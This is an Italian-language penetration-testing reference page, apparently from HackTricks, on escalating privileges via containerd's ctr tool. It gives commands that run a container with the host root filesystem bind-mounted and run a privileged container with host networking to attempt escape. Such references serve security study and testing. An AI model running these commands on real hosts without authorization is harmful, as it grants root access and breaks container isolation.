# <span class="translation-source-anchor" id="containerd-ctr-privilege-escalation"></span>Escalation dei privilegi con Containerd (ctr)

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="basic-information"></span>Informazioni di base

Vai al seguente link per scoprire **dove si collocano `containerd` e `ctr` nello stack dei container**:

{{#ref}}
container-security/runtimes-and-engines.md
{{#endref}}

## PE 1

Se trovi il comando `ctr` nell'host, la CLI nativa inclusa in containerd:<sup>[[1]](#references)</sup>

```bash
which ctr
/usr/bin/ctr
```

Puoi elencare le immagini note a containerd:<sup>[[2]](#references)</sup>

```bash
ctr image list
REF                                  TYPE                                                 DIGEST                                                                  SIZE      PLATFORMS   LABELS
registry:5000/alpine:latest application/vnd.docker.distribution.manifest.v2+json sha256:0565dfc4f13e1df6a2ba35e8ad549b7cb8ce6bccbc472ba69e3fe9326f186fe2 100.1 MiB linux/amd64 -
registry:5000/ubuntu:latest application/vnd.docker.distribution.manifest.v2+json sha256:ea80198bccd78360e4a36eb43f386134b837455dc5ad03236d97133f3ed3571a 302.8 MiB linux/amd64 -
```

Quindi **esegui una di queste immagini con la root dell'host montata ricorsivamente in bind sulla root del container**:<sup>[[3]](#references)[[4]](#references)</sup>

```bash
ctr run --mount type=bind,src=/,dst=/,options=rbind -t registry:5000/ubuntu:latest ubuntu bash
```

## PE 2

Esegui un container in modalità privilegiata e verifica se è possibile evadere dal container.\
Puoi eseguire un container privilegiato usando la rete dell'host:<sup>[[5]](#references)[[6]](#references)</sup>

```bash
 ctr run --privileged --net-host -t registry:5000/modified-ubuntu:latest ubuntu bash
```

`--privileged` concede al processo le capacità Linux effettive del chiamante e rimuove diversi controlli di isolamento, ma la possibilità di evadere dal container dipende dall'ambiente; per verificare se è possibile, usa le tecniche descritte nella pagina seguente:<sup>[[5]](#references)</sup>

{{#ref}}
container-security/
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [Introduzione a containerd](https://github.com/containerd/containerd/blob/main/docs/getting-started.md)
- [2] [Implementazione del comando ctr image](https://github.com/containerd/containerd/blob/main/cmd/ctr/commands/images/images.go)
- [3] [Implementazione del comando ctr run](https://github.com/containerd/containerd/blob/main/cmd/ctr/commands/run/run.go)
- [4] [Documentazione del kernel Linux sui sottoalberi condivisi](https://docs.kernel.org/filesystems/sharedsubtree.html)
- [5] [Pacchetto OCI di containerd: `WithPrivileged`](https://pkg.go.dev/github.com/containerd/containerd%40v1.7.33/oci)
- [6] [Flag del comando `ctr` di containerd](https://github.com/containerd/containerd/blob/main/cmd/ctr/commands/commands.go)

{{#include ../../banners/hacktricks-training.md}}
